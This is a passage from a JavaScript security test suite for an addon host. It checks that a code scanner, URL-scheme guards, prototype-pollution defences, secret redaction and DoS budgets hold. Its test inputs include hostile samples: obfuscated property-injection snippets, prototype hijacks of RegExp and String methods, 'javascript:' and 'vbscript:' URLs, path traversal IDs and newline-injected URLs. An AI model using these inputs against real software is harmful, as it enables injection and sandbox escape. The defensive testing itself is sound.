    `const m = new Map([['a', 'inn'], ['b', 'er']]); m.delete('a'); let s = ''; for (const v of m.values()) s += v; el[s] = 'x';`,
    `const m = new Map([['a', 'inn'], ['b', 'er']]); m.delete('a'); const box = { s: '' }; for (const v of m.values()) box.s += v; el[box.s] = 'x';`,
  ];
  for (const attack of mapAttackCases) {
    assert.equal(parseAndScan(attack).ok, false, `Map mutation attack must stay blocked: ${attack}`);
  }
  const mapDisposeBenign = `
    const store = new Map();
    function save(id, val) { store.set(id, val); }
    function read(id) {
      const obj = store.get(id);
      if (!obj) return null;
      const ks = Object.keys(obj);
      for (let i = 0; i < ks.length; i += 1) {
        const key = ks[i];
        void obj[key];
      }
      return obj;
    }
    function dispose() { store.clear(); }
    dispose();
  `;
  assert.equal(parseAndScan(mapDisposeBenign).ok, true, 'Map.clear() in dispose must not poison dynamic map.get() lookups');

  const cyclicSrc = `
    function a(x) { return b(x); }
    function b(x) { return c(x); }
    function c(x) { return d(x); }
    function d(x) { return e(x); }
    function e(x) { return a(x); }
    const r = a({ p: 1, q: { r: 2 } });
    console.log(r);
  `;
  const cycScan = analyzeEstreeProgram(acorn.parse(cyclicSrc, { ecmaVersion: 'latest', sourceType: 'script' }));
  assert.equal(cycScan.ok, true);
}));

// ---------------------------------------------------------------------------
// 4. Prototype-pollution immunity: RegExp.prototype.exec, Symbol.replace, Object.prototype
// ---------------------------------------------------------------------------
test('remote-host-transport & remote-host-bridge resist RegExp.prototype.exec hijacking', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0142', async () => {
  const origExec = RegExp.prototype.exec;
  const stolen = [];
  try {
    RegExp.prototype.exec = function hijackedExec(str) {
      stolen.push(String(str));
      return ['hijacked'];
    };

    const payloadB64 = Buffer.from(
      JSON.stringify({
        v: 1,
        url: 'http://127.0.0.1:41234',
        token: 'abcdef0123456789abcdef0123456789',
      }),
      'utf8'
    ).toString('base64url');
    const parsed = parsePairingCode(`${PAIRING_CODE_PREFIX}${payloadB64}`);
    assert.equal(parsed.ok, true);
    assert.equal(parsed.token, 'abcdef0123456789abcdef0123456789');
    assert.equal(stolen.length, 0, 'Bearer pairing token must never leak to polluted RegExp.prototype.exec');

    const { doc, win } = makeMinimalDom();
    const bridge = createRemoteHostBridge({
      doc,
      win,
      storagePrefix: 'extenra-test:',
      transport: createRemoteHostTransport({ baseUrl: 'http://127.0.0.1:41234', token: 'a'.repeat(32) }),
    });
    try {
      const saveRes = await bridge.port.saveSettings('../escape', { ok: true });
      assert.equal(saveRes.ok, false);
      assert.equal(saveRes.reason, 'ERR_INVALID_PLUGIN_ID');
      assert.equal(stolen.length, 0, 'PLUGIN_ID_RE validation must not delegate to polluted RegExp.prototype.exec');
    } finally {
      bridge.dispose();
    }
  } finally {
    RegExp.prototype.exec = origExec;
  }
}));

test('dom-guard hasForbiddenUrlScheme resists String.prototype.replace & Symbol.replace hijacking', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0143', () => {
  const origReplace = String.prototype.replace;
  const origSymReplace = RegExp.prototype[Symbol.replace];
  try {
    String.prototype.replace = () => 'https://safe.example';
    RegExp.prototype[Symbol.replace] = () => 'https://safe.example';

    assert.equal(hasForbiddenUrlScheme('java\tscript:alert(1)'), true);
    assert.equal(hasForbiddenUrlScheme('\u0000javascript:void(0)'), true);
    assert.equal(hasForbiddenUrlScheme('  DaTa:text/html,x'), true);
    assert.equal(hasForbiddenUrlScheme('vbscript:msgbox(1)'), true);
    assert.equal(hasForbiddenUrlScheme('https://example.com/ok'), false);

    const { doc } = makeMinimalDom();
    assert.throws(() => createElementSafe(doc, 'a', { href: 'java\nscript:alert(1)' }));
  } finally {
    String.prototype.replace = origReplace;
    RegExp.prototype[Symbol.replace] = origSymReplace;
  }
}));

test('wrapHostBridgePort resists Object.prototype setter pollution and ignores inherited prototype methods', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0144', () => {
  const leaked = [];
  Object.defineProperty(Object.prototype, 'setPortalClaim', {
    configurable: true,
    enumerable: false,
    set(val) {
      leaked.push(val);
    },
    get() {
      return undefined;
    },
  });
  Object.defineProperty(Object.prototype, 'readConfigScope', {
    configurable: true,
    enumerable: false,
    value: () => 'injected-proto-config-method',
  });
  Object.defineProperty(Object.prototype, 'approveAddonTrust', {
    configurable: true,
    enumerable: false,
    value: () => 'injected-proto-trust-method',
  });
  try {
    const rawPort = {};
    for (const m of HOST_BRIDGE_PORT_REQUIRED_METHODS) {
      Object.defineProperty(rawPort, m, {
        value: async () => ({ ok: true }),
        enumerable: true,
        configurable: true,
        writable: true,
      });
    }
    const wrapped = wrapHostBridgePort(rawPort);
    assert.equal(Object.getPrototypeOf(wrapped), null);
    assert.equal(Object.prototype.hasOwnProperty.call(wrapped, 'readConfigScope'), false);
    assert.equal(wrapped.readConfigScope, undefined);
    assert.equal(Object.prototype.hasOwnProperty.call(wrapped, 'approveAddonTrust'), false);
    assert.equal(wrapped.approveAddonTrust, undefined);
    assert.equal(leaked.length, 0);
  } finally {
    delete Object.prototype.setPortalClaim;
    delete Object.prototype.readConfigScope;
    delete Object.prototype.approveAddonTrust;
  }
}));

// ---------------------------------------------------------------------------
// 5. Restricted addon Shadow DOM enforcement & Remote Web document-transform filter
// ---------------------------------------------------------------------------
test('slot-manager & remote-bootstrap enforce Shadow DOM for restricted addons and block document-transform', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0145', async () => {
  const { doc, body } = makeMinimalDom();
  const anchorEl = doc.createElement('div');
  anchorEl.setAttribute('data-testid', 'status-bar');
  body.appendChild(anchorEl);

  const sm = createSlotManager(doc, {
    uiAnchors: { 'status-bar': ['[data-testid="status-bar"]'] },
  });

  // Restricted plugin with slotDef shadow:false is forced into Shadow DOM (never light DOM)
  const restrictedRoot = sm.mountSlot(
    {
      pluginId: 'restricted-p',
      trustLevel: 'restricted',
      uiSlots: [{ slotId: 'restricted-p.bar', slot: 'status-bar', anchor: 'status-bar', shadow: false }],
    },
    'restricted-p.bar'
  );
  assert.ok(restrictedRoot);
  assert.equal(restrictedRoot.parentNode.tagName, '#SHADOW-ROOT');
  sm.disposePluginSlots('restricted-p');

  // Restricted plugin explicitly requesting opts.shadow=false fails closed
  assert.throws(
    () =>
      sm.mountSlot(
        {
          pluginId: 'restricted-p',
          trustLevel: 'restricted',
          uiSlots: [{ slotId: 'restricted-p.bar', slot: 'status-bar', anchor: 'status-bar', shadow: false }],
        },
        'restricted-p.bar',
        { shadow: false }
      ),
    /ERR_RESTRICTED_LIGHT_DOM_FORBIDDEN/
  );

  assert.throws(
    () =>
      sm.mountSlot(
        {
          pluginId: 'restricted-p',
          trustLevel: 'restricted',
          uiSlots: [{ slotId: 'restricted-p.dt', slot: 'document-transform', anchor: 'status-bar' }],
        },
        'restricted-p.dt'
      ),
    /ERR_RESTRICTED_LIGHT_DOM_FORBIDDEN/
  );

  // Trusted plugin can mount light-DOM when declared
  const trustedEl = sm.mountSlot(
    {
      pluginId: 'trusted-p',
      trustLevel: 'trusted',
      uiSlots: [{ slotId: 'trusted-p.bar', slot: 'status-bar', anchor: 'status-bar', shadow: false }],
    },
    'trusted-p.bar'
  );
  assert.ok(trustedEl);
  assert.equal(trustedEl.shadowRoot, null);
  sm.disposePluginSlots('trusted-p');

  // Remote Web bootstrap filters 'document-transform' slots out for external dynamic addons
  const { doc: rDoc, win: rWin } = makeMinimalDom();
  const kernel = createRendererKernel(rDoc, rWin);
  let capturedSlotMountError = null;
  let capturedBarShadow = false;
  const statusBarEl = rDoc.createElement('div');
  statusBarEl.setAttribute('data-testid', 'layout-status-bar');
  rDoc.body.appendChild(statusBarEl);
  const regRes = registerAddon(
    {
      pluginMeta: {
        schemaVersion: 4,
        pluginId: 'ext-dt',
        displayName: 'External DT',
        version: '1.0.0',
        trustLevel: 'trusted',
        uiSlots: [
          { slotId: 'ext-dt.dt', slot: 'document-transform', anchor: 'status-bar', shadow: false },
          { slotId: 'ext-dt.bar', slot: 'status-bar', anchor: 'status-bar', shadow: false },
        ],
      },
      entryKey: 'index.js',
      registerModules(defineJs) {
        defineJs('index.js', function (module) {
          module.exports = function activate(addonHost) {
            try {
              addonHost.dom.mountSlot('ext-dt.dt');
            } catch (err) {
              capturedSlotMountError = err;
            }
            const bar = addonHost.dom.mountSlot('ext-dt.bar', { fallbackToBody: true });
            capturedBarShadow = Boolean(bar && bar.parentNode && bar.parentNode.tagName === '#SHADOW-ROOT');
          };
        });
      },
    },
    { win: rWin }
  );
  assert.equal(regRes.ok, true);
  const bootRes = await bootRemoteWebHost({
    doc: rDoc,
    win: rWin,
    profile: ANTIGRAVITY_REMOTE_WEB_PROFILE,
    kernel,
    addons: [],
  });
  assert.equal(bootRes.ok, true);
  assert.ok(capturedSlotMountError, 'document-transform slot must be stripped from external dynamic addon');
  assert.equal(capturedBarShadow, true, 'external dynamic addon slots must be forced into Shadow DOM');
  if (typeof bootRes.dispose === 'function') bootRes.dispose();
}));

// ---------------------------------------------------------------------------
// 6. DoS budgets, RFC 9637, Ajv >1024 uniqueItems, text-redactor escapes, diagnostics
// ---------------------------------------------------------------------------
test('net-policy, secrets-policy, primordial-json, text-redactor & json-schema-validator edge guards', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0146', () => {
  // Sparse array DoS in net-policy (fail closed fast)
  const hugeSparse = new Array(5000000);
  hugeSparse[0] = ['X-Test', '1'];
  const hdrRes = sanitizeNetHeaders(hugeSparse);
  assert.equal(Object.getPrototypeOf(hdrRes), null);
  assert.deepEqual(Object.keys(hdrRes), []);
  const permRes = validateNetPermissions({ httpsHosts: hugeSparse });
  assert.equal(permRes.ok, false);
  assert.equal(isPublicFqdnHost('api.example.com', { forbiddenHosts: hugeSparse }), false);

  // RFC 9637 3fff::/20 IPv6 documentation range blocked
  assert.equal(isPrivateOrReservedIp('3fff::1'), true);
  assert.equal(isPrivateOrReservedIp('3fff:0fff:ffff::1'), true);

  // Defensive RegExp getters prevent cross-caller lastIndex mutation
  assert.notEqual(netPolicyMod.PUBLIC_FQDN_RE, netPolicyMod.PUBLIC_FQDN_RE);
  assert.notEqual(netPolicyMod.NAMED_LOOPBACK_TARGET_RE, netPolicyMod.NAMED_LOOPBACK_TARGET_RE);

  // secrets-policy: sparse array fast + non-index secret property caught by KEY NAME (non-signature value) + defensive RegExp getters
  const sparseSecret = new Array(5000000);
  sparseSecret.password = 'plain-non-signature-secret';
  const secHit = findPlaintextSecretInObject(sparseSecret);
  assert.equal(secHit.found, true);
  assert.notEqual(secretsPolicyMod.SECRET_KEY_RE, secretsPolicyMod.SECRET_KEY_RE);
  assert.notEqual(secretsPolicyMod.HEADER_NAME_RE, secretsPolicyMod.HEADER_NAME_RE);

  // secrets-policy: key-budget ceiling fails closed without scanning unbounded properties
  const wideObj = {};
  for (let i = 0; i < 270000; i += 1) wideObj[`k${i}`] = 1;
  assert.equal(findPlaintextSecretInObject(wideObj).found, true);

  // primordial-json: low-output DAG and exact maxNodes boundary hit ERR_JSON_MAX_NODES_EXCEEDED
  assert.throws(() => safeJsonStringify({ a: 1, b: 2 }, { maxNodes: 2 }), /ERR_JSON_MAX_NODES_EXCEEDED/);
  let dag = { v: 1 };
  for (let i = 0; i < 16; i += 1) {
    dag = { a: dag, b: dag };
  }
  assert.throws(
    () => safeJsonStringify(dag, { maxNodes: 500, maxOutputChars: 10 * 1024 * 1024 }),
    /ERR_JSON_MAX_NODES_EXCEEDED/
  );

  // text-redactor: escaped quotes inside JSON-serialized secret do not leak suffix
  const rawJson = '{"api_key":"secret-prefix\\"middle\\"secret-suffix","safe":"ok"}';
  const redacted = redactSensitiveText(rawJson);
  assert.equal(redacted.includes('secret-prefix'), false);
  assert.equal(redacted.includes('secret-suffix'), false);
  assert.equal(redacted.includes('"safe":"ok"'), true);

  // json-schema-validator: uniqueItems > 1024 items still detects duplicates at tail
  const arr1200 = [];
  for (let i = 0; i < 1199; i += 1) arr1200.push(`item-${i}`);
  arr1200.push('item-1198');
  const validateUnique = compileSchemaValidator({ type: 'array', uniqueItems: true });
  assert.equal(validateUnique(arr1200), false);

  // diagnostic-normalizer & allowlist: bus payload & ui condition codes registered as validation
  for (const code of [
    'ERR_BUS_PAYLOAD_CIRCULAR',
    'ERR_BUS_PAYLOAD_NON_SERIALIZABLE',
    'ERR_BUS_PAYLOAD_TOO_DEEP',
    'ERR_UI_CONDITION_TOO_COMPLEX',
  ]) {
    assert.equal(isRegisteredDiagnosticCode(code), true, `Expected registered diagnostic code: ${code}`);
    const diag = normalizeHostDiagnostic(code);
    assert.equal(diag.code, code);
    assert.equal(diag.category, 'validation');
  }

  // port-allocation-policy & service-bus-policy ID alignment + single-snapshot getter defense
  assert.equal(isValidPortPluginId('valid-plugin-1'), true);
  assert.equal(isValidPortPluginId('UPPER'), false);
  assert.equal(isValidPortPluginId('-leading-dash'), false);
  assert.equal(validateServiceName('valid-plugin-1', 'valid-plugin-1.status').ok, true);
  assert.equal(validateServiceName('UPPER', 'UPPER.status').ok, false);

  let portReads = 0;
  const leaseWithGetter = {
    pluginId: 'demo',
    serviceName: 'api',
    host: '127.0.0.1',
    get port() {
      portReads += 1;
      return portReads === 1 ? 45000 : 80;
    },
  };
  const view = sanitizePublicLeaseView(leaseWithGetter);
  assert.equal(view.port, 45000);
  assert.equal(portReads, 1);

  // ui-schema-validator condition node budget (> 256 nodes fails closed for both all and any)
  const leafCond = { field: 'a', eq: 1 };
  const clauses = [];
  for (let i = 0; i < 270; i += 1) clauses.push(leafCond);
  const condVal = validateUiCondition({ all: clauses });
  assert.equal(condVal.ok, false);
  assert.equal(condVal.reason, 'ERR_UI_CONDITION_TOO_COMPLEX');
  assert.equal(evaluateUiCondition({ all: clauses }, { a: 1 }), false);
  const anyVal = validateUiCondition({ any: clauses });
  assert.equal(anyVal.ok, false);
  assert.equal(anyVal.reason, 'ERR_UI_CONDITION_TOO_COMPLEX');
  assert.equal(evaluateUiCondition({ any: clauses }, { a: 1 }), false);

  // safe-json exposes frozen DANGEROUS_KEYS array, not mutable Set
  assert.equal(Array.isArray(safeJsonMod.DANGEROUS_KEYS), true);
  assert.equal(Object.isFrozen(safeJsonMod.DANGEROUS_KEYS), true);
  assert.equal('DANGEROUS_KEY_SET' in safeJsonMod, false);
}));

// ---------------------------------------------------------------------------
// 7. fs-lock-atomic cleanup safety when owner token is missing
// ---------------------------------------------------------------------------
test('fs-lock-atomic does not delete lock dir when owner token is missing', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0147', () => {
  const tmp = makeTmpDir('extenra-lock-safety-');
  try {
    const lockDir = path.join(tmp, 'test.lock');
    const acq = acquireExclusiveLockDetailed(lockDir, 60000);
    assert.equal(acq.ok, true);

    // Simulate owner file removed / replaced by another owner before release
    const ownerFile = path.join(lockDir, 'owner.json');
    if (fs.existsSync(ownerFile)) fs.unlinkSync(ownerFile);
    releaseExclusiveLock(lockDir, acq.token);
    // Because diskToken is null, cleanupOwnedLockDir must NOT remove the lock directory
    assert.equal(fs.existsSync(lockDir), true);
  } finally {
    rmSafe(tmp);
  }
}));

// ---------------------------------------------------------------------------
// 8. net-fetch-broker duplicate requestId cancel-all & HTTP 303 HEAD preservation
// ---------------------------------------------------------------------------
test('net-fetch-broker cancels all duplicate requestIds and preserves HEAD on HTTP 303 redirect', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0148', async () => {
  const { EventEmitter } = require('node:events');
  const receivedHttpsMethods = [];
  const fakeHttps = {
    request(options, onResponse) {
      const req = new EventEmitter();
      req.destroy = () => {};
      req.setTimeout = () => {};
      req.write = () => {};
      req.end = () => {
        receivedHttpsMethods.push(`${options.method} ${options.path}`);
        const res = new EventEmitter();
        res.resume = () => {};
        if (options.path === '/redirect-303') {
          res.statusCode = 303;
          res.headers = { location: '/target' };
          onResponse(res);
          queueMicrotask(() => res.emit('end'));
          return;
        }
        res.statusCode = 200;
        res.headers = { 'content-type': 'text/plain' };
        onResponse(res);
        queueMicrotask(() => {
          if (options.method !== 'HEAD') res.emit('data', Buffer.from('ok'));
          res.emit('end');
        });
      };
      return req;
    },
  };

  const server = http.createServer((req, res) => {
    if (req.url === '/slow') {
      const timer = setTimeout(() => {
        if (!res.writableEnded) {
          res.writeHead(200, { Connection: 'close' });
          res.end('late');
        }
      }, 5000);
      timer.unref();
      req.on('close', () => clearTimeout(timer));
      return;
    }
    res.writeHead(404, { Connection: 'close' });
    res.end();
  });

  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  const port = server.address().port;
  const broker = createNetFetchBroker({
    namedLoopbackTargets: { localtest: port },
    httpsModule: fakeHttps,
    lookupFn: async () => [{ address: '93.184.216.34', family: 4 }],
  });
  const httpsBinding = {
    pluginId: 'net-test',
    httpsHosts: ['example.com'],
    allowLoopback: false,
    localLoopback: [],
    userApprovedHttps: false,
  };
  const loopbackBinding = {
    pluginId: 'net-test',
    httpsHosts: [],
    allowLoopback: true,
    localLoopback: ['localtest'],
    userApprovedHttps: false,
  };

  try {
    // HTTP 303 preserves HEAD method and rewrites POST to GET
    const headRes = await broker.fetchForPlugin(httpsBinding, 'https://example.com/redirect-303', {
      method: 'HEAD',
      requestId: 'req-303-head',
    });
    assert.equal(headRes.ok, true);
    assert.equal(headRes.status, 200);
    assert.deepEqual(receivedHttpsMethods, ['HEAD /redirect-303', 'HEAD /target']);

    const postRes = await broker.fetchForPlugin(httpsBinding, 'https://example.com/redirect-303', {
      method: 'POST',
      body: 'payload',
      requestId: 'req-303-post',
    });
    assert.equal(postRes.ok, true);
    assert.deepEqual(receivedHttpsMethods.slice(2), ['POST /redirect-303', 'GET /target']);

    // Duplicate requestId: aborting cancels BOTH in-flight requests
    const pA = broker.fetchForPlugin(loopbackBinding, `http://127.0.0.1:${port}/slow`, {
      method: 'GET',
      requestId: 'dup-req-id',
      timeoutMs: 4000,
    });
    const pB = broker.fetchForPlugin(loopbackBinding, `http://127.0.0.1:${port}/slow`, {
      method: 'GET',
      requestId: 'dup-req-id',
      timeoutMs: 4000,
    });
    await new Promise((r) => setTimeout(r, 60));
    const aborted = broker.abortRequest('dup-req-id');
    assert.equal(aborted, true);
    const [resA, resB] = await Promise.all([pA, pB]);
    assert.equal(resA.ok, false);
    assert.equal(resB.ok, false);
  } finally {
    if (typeof server.closeAllConnections === 'function') server.closeAllConnections();
    await new Promise((resolve) => server.close(resolve));
  }
}));

// ---------------------------------------------------------------------------
// 9. UI/UX lifecycle: toast-manager & status-item-registry dispose(), Hub CLI, WCAG contrast, domain-enums
// ---------------------------------------------------------------------------
test('toast-manager & status-item-registry expose dispose(), clean dialogs/fallback/listeners, Hub CLI path is valid, and WCAG AA pairs pass >= 4.5:1', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0149', () => {
  const { doc, win } = makeMinimalDom();
  const makeMockTheme = (onUnsub) => ({
    getSnapshot: () => ({ mode: 'dark', locale: 'en' }),
    buildTokenCss: () => '',
    t: (k) => k,
    createThemeHandle: () => ({
      onDidChange: () => () => {
        onUnsub();
      },
    }),
  });
  let toastThemeUnsubCalls = 0;
  const toasts = createToastAndDialogManager(doc, win, {
    themeAndI18n: makeMockTheme(() => {
      toastThemeUnsubCalls += 1;
    }),
  });
  assert.equal(typeof toasts.dispose, 'function');
  toasts.showToast('demo-p', { message: 'hello' });
  const confirmPromise = toasts.confirm('demo-p', { title: 'Confirm', message: 'Proceed?' });
  toasts.dispose();
  assert.equal(toastThemeUnsubCalls >= 1, true);
  assert.equal(doc.querySelector('[data-addon-host-toast-root="1"]'), null);
  assert.ok(confirmPromise && typeof confirmPromise.then === 'function');

  let statusThemeUnsubCalls = 0;
  const statusReg = createStatusItemRegistry(doc, win, {
    surface: 'remote-web',
    themeAndI18n: makeMockTheme(() => {
      statusThemeUnsubCalls += 1;
    }),
  });
  assert.equal(typeof statusReg.dispose, 'function');
  statusReg.registerStatusItem('demo-p', { id: 'item1', label: 'Status' });
  assert.ok(doc.querySelector('[data-addon-host-fallback-statusbar="1"]'));
  statusReg.dispose();
  assert.equal(statusThemeUnsubCalls >= 1, true);
  assert.equal(doc.querySelector('[data-addon-host-fallback-statusbar="1"]'), null);

  // Hub HTML points to real bin/addon-host.js and never non-existent bin/antigravity-addon-host.js
  const hubFiles = buildHubFiles();
  const hubHtml = hubFiles['index.html'];
  assert.equal(typeof hubHtml, 'string');
  assert.equal(hubHtml.includes('bin/antigravity-addon-host.js'), false);
  assert.equal(hubHtml.includes('node bin/addon-host.js'), true);

  // WCAG 2.1 AA contrast verification (>= 4.5:1) parsed directly from host-settings-ui PANEL_CSS
  const settingsUiSrc = fs.readFileSync(
    path.join(REPO_ROOT, 'src', 'runtime', 'renderer', 'host-settings-ui.js'),
    'utf8'
  );
  const panelCssMatch = /const PANEL_CSS = `([\s\S]*?)`;/.exec(settingsUiSrc);
  assert.ok(panelCssMatch, 'PANEL_CSS must exist in host-settings-ui.js');
  const panelCss = panelCssMatch[1];
  assert.equal(/@media\s*\(\s*prefers-color-scheme:\s*light\s*\)/.test(panelCss), false, 'Light theme must not be gated by OS media query');
  const darkBlock = /:host\s*\{([\s\S]*?)\}/.exec(panelCss)[1];
  const lightBlock = /:host\(\[data-theme="light"\]\)\s*\{([\s\S]*?)\}/.exec(panelCss)[1];
  const parseCssVars = (block) => {
    const vars = {};
    const re = /(--[a-z0-9-]+)\s*:\s*([^;]+);/gi;
    let m;
    while ((m = re.exec(block)) !== null) vars[m[1]] = m[2].trim();
    return vars;
  };
  const parseColor = (raw) => {
    const hex = /^#([0-9a-f]{6})$/i.exec(raw);
    if (hex) {
      return [
        parseInt(hex[1].slice(0, 2), 16),
        parseInt(hex[1].slice(2, 4), 16),
        parseInt(hex[1].slice(4, 6), 16),
        1,
      ];
    }
    const rgba = /^rgba?\(\s*(\d+)\s*,\s*(\d+)\s*,\s*(\d+)(?:\s*,\s*([0-9.]+))?\s*\)$/i.exec(raw);
    if (rgba) {
      return [Number(rgba[1]), Number(rgba[2]), Number(rgba[3]), rgba[4] !== undefined ? Number(rgba[4]) : 1];
    }
    throw new Error(`Unsupported color in PANEL_CSS: ${raw}`);
  };
  const blendOver = (fgRaw, bgHex) => {
    const [r, g, b, a] = parseColor(fgRaw);
    const [br, bg, bb] = parseColor(bgHex);
    const toHex = (n) => Math.round(n).toString(16).padStart(2, '0');
    return `#${toHex(r * a + br * (1 - a))}${toHex(g * a + bg * (1 - a))}${toHex(b * a + bb * (1 - a))}`;
  };
  const darkVars = parseCssVars(darkBlock);
  const lightVars = parseCssVars(lightBlock);
  const darkBase = '#0f172a';
  const lightBase = '#ffffff';
  const cssPairs = [
    [darkBase, darkVars['--text-primary'], 'dark --text-primary'],
    [darkBase, darkVars['--text-secondary'], 'dark --text-secondary'],
    [darkBase, darkVars['--text-muted'], 'dark --text-muted'],
    [blendOver(darkVars['--btn-primary-bg'], darkBase), darkVars['--btn-primary-fg'], 'dark .ah-btn-primary'],
    [blendOver(darkVars['--code-bg'], darkBase), darkVars['--code-fg'], 'dark .ah-cmd-code'],
    [blendOver(darkVars['--panel-inset-bg'], darkBase), darkVars['--text-secondary'], 'dark .ah-install-guide'],
    [lightBase, lightVars['--text-primary'], 'light --text-primary'],
    [lightBase, lightVars['--text-secondary'], 'light --text-secondary'],
    [lightBase, lightVars['--text-muted'], 'light --text-muted'],
    [blendOver(lightVars['--btn-primary-bg'], lightBase), lightVars['--btn-primary-fg'], 'light .ah-btn-primary'],
    [blendOver(lightVars['--code-bg'], lightBase), lightVars['--code-fg'], 'light .ah-cmd-code'],
    [blendOver(lightVars['--panel-inset-bg'], lightBase), lightVars['--text-secondary'], 'light .ah-install-guide'],
    [lightVars['--accent-strong'], '#ffffff', 'light active lang btn'],
  ];
  for (const [bg, fg, label] of cssPairs) {
    const ratio = contrastRatio(bg, fg);
    assert.ok(ratio >= 4.5, `Expected WCAG AA >= 4.5:1 for ${label} (${fg} on ${bg}), got ${ratio.toFixed(2)}`);
  }

  // Every exported enum bag in domain-enums is null-prototype, frozen, and actively imported by production code
  const prodRootDirs = [
    path.join(REPO_ROOT, 'src'),
    path.join(REPO_ROOT, 'packages', 'sdk', 'src'),
    path.join(REPO_ROOT, 'packages', 'sdk', 'bin'),
    path.join(REPO_ROOT, 'scripts'),
    path.join(REPO_ROOT, 'bin'),
  ];
  const prodSources = [];
  const collectJs = (dir) => {
    if (!fs.existsSync(dir)) return;
    for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
      const full = path.join(dir, ent.name);
      if (ent.isDirectory()) {
        if (ent.name !== 'dist' && ent.name !== 'node_modules') collectJs(full);
      } else if (/\.(c|m)?js$/.test(ent.name) && full !== path.join(REPO_ROOT, 'src', 'core', 'domain-enums.js')) {
        prodSources.push(fs.readFileSync(full, 'utf8'));
      }
    }
  };
  for (const d of prodRootDirs) collectJs(d);
  for (const [name, val] of Object.entries(domainEnums)) {
    if (typeof val === 'function') continue;
    assert.equal(Object.getPrototypeOf(val), null, `${name} must use null prototype`);
    assert.equal(Object.isFrozen(val), true, `${name} must be frozen`);
    assert.ok(
      prodSources.some((src) => src.includes(name)),
      `${name} must be actively referenced in production code (no dead enum bags)`
    );
  }
}));

// ---------------------------------------------------------------------------
// 10. build-remote control-char URL rejection & host-settings-ui deferred scroll/focus + inline theme
// ---------------------------------------------------------------------------
test('build-remote URL normalizers reject control characters', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0150', () => {
  assert.throws(
    () => normalizeUpdateBaseUrl('https://example.com/base\r\n// @grant unsafeWindow'),
    /ERR_UPDATE_BASE_URL_UNSAFE/
  );
  assert.throws(
    () => normalizeHostLibUrl('https://example.com/lib.js\n// injected'),
    /ERR_HOST_LIB_URL_UNSAFE/
  );
}));

test('host-settings-ui openHostBridgeSection defers focus & scroll until async panel render completes', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0151', async () => {
  const { doc, win, body } = makeMinimalDom();
  const modal = doc.createElement('div');
  modal.className = 'settings-modal-container';
  const sidebar = doc.createElement('div');
  sidebar.setAttribute('data-testid', 'settings-sidebar');
  const navList = doc.createElement('div');
  for (const label of ['General', 'Appearance', 'Account']) {
    const navBtn = doc.createElement('button');
    navBtn.setAttribute('data-testid', `settings-nav-item-${label.toLowerCase()}`);
    navBtn.textContent = label;
    navList.appendChild(navBtn);
  }
  sidebar.appendChild(navList);
  const contentPane = doc.createElement('div');
  contentPane.className = 'settings-content';
  const existingPanel = doc.createElement('div');
  existingPanel.textContent = 'General Settings';
  contentPane.appendChild(existingPanel);
  modal.appendChild(sidebar);
  modal.appendChild(contentPane);
  body.appendChild(modal);

  let resolveState = null;
  const ui = createHostSettingsUi(doc, win, {
    settingsUi: ANTIGRAVITY_HOST_PROFILE.settingsUi,
    hostBridge: {
      getHostAdminState: () =>
        new Promise((resolve) => {
          resolveState = resolve;
        }),
      setRemoteAddonPreference: async () => ({ ok: true }),
      setHostLocalePreference: async () => ({ ok: true }),
      rebuildRemoteBundle: async () => ({ ok: true }),
      approveAddonTrust: async () => ({ ok: true }),
      revokeAddonTrust: async () => ({ ok: true }),
    },
  });
  ui.ensureMount();
  const opened = ui.openHostBridgeSection();
  assert.equal(opened, true);
  assert.equal(typeof resolveState, 'function');

  // Resolve initial async state so renderPanel renders [data-ah-section="remote-bridge"]
  resolveState({
    ok: true,
    hostVersion: '5.0.1',
    locale: 'en',
    addons: [],
    remoteBundle: { built: false, hasUserscript: false, addons: [] },
    remoteBridge: { running: false, listening: false },
  });
  await new Promise((r) => setTimeout(r, 30));

  const sr = ui.getClosedShadowRoots()[0];
  const bridgeSec = sr ? sr.querySelector('[data-ah-section="remote-bridge"]') : null;
  assert.ok(bridgeSec, 'Remote bridge section must render after async getState resolves');
  assert.equal(bridgeSec.getAttribute('tabindex'), '-1');
  assert.ok(bridgeSec.focusedCount >= 1, 'Deferred focus must run once remote-bridge section renders');
  assert.ok(bridgeSec.scrolledCount >= 1, 'Deferred scrollIntoView must run once remote-bridge section renders');
  ui.dispose();
  assert.equal(ui.openHostBridgeSection(), false);

  // Unmounted UI openHostBridgeSection returns false cleanly
  const { doc: emptyDoc, win: emptyWin } = makeMinimalDom();
  const unmountedUi = createHostSettingsUi(emptyDoc, emptyWin, {
    settingsUi: ANTIGRAVITY_HOST_PROFILE.settingsUi,
  });
  assert.equal(unmountedUi.openHostBridgeSection(), false);
  unmountedUi.dispose();
}));

// ---------------------------------------------------------------------------
// 11. primordial-json & kernel sanitizeJsonPayload budgets + text-redactor single-quote escapes
// ---------------------------------------------------------------------------
test('primordial-json & kernel sanitizeJsonPayload enforce depth/array/output budgets and text-redactor handles single quotes', veridgerCase('ANTIGRAVITY_NATIVE_ADDON_HOST-TC-SEC-0152', async () => {
  // Depth limit
  let deepObj = { v: 1 };
  for (let i = 0; i < 70; i += 1) deepObj = { next: deepObj };
  assert.throws(() => safeJsonStringify(deepObj), /ERR_JSON_MAX_DEPTH_EXCEEDED/);

  // Output char limit
  assert.throws(() => safeJsonStringify({ s: 'a'.repeat(500) }, { maxOutputChars: 100 }), /ERR_JSON_OUTPUT_TOO_LARGE/);

  // Sparse / oversized array limit
  const bigSparse = new Array(100000);
  assert.throws(() => safeJsonStringify(bigSparse), /ERR_JSON_ARRAY_TOO_LARGE/);

  // Circular structure detection
  const cyc = {};
  cyc.self = cyc;
  assert.throws(() => safeJsonStringify(cyc), /circular/i);

  // Spoofed Symbol.toStringTag = 'Date' must NOT fool isNativeDate
  const fakeDate = { [Symbol.toStringTag]: 'Date', ok: 1 };
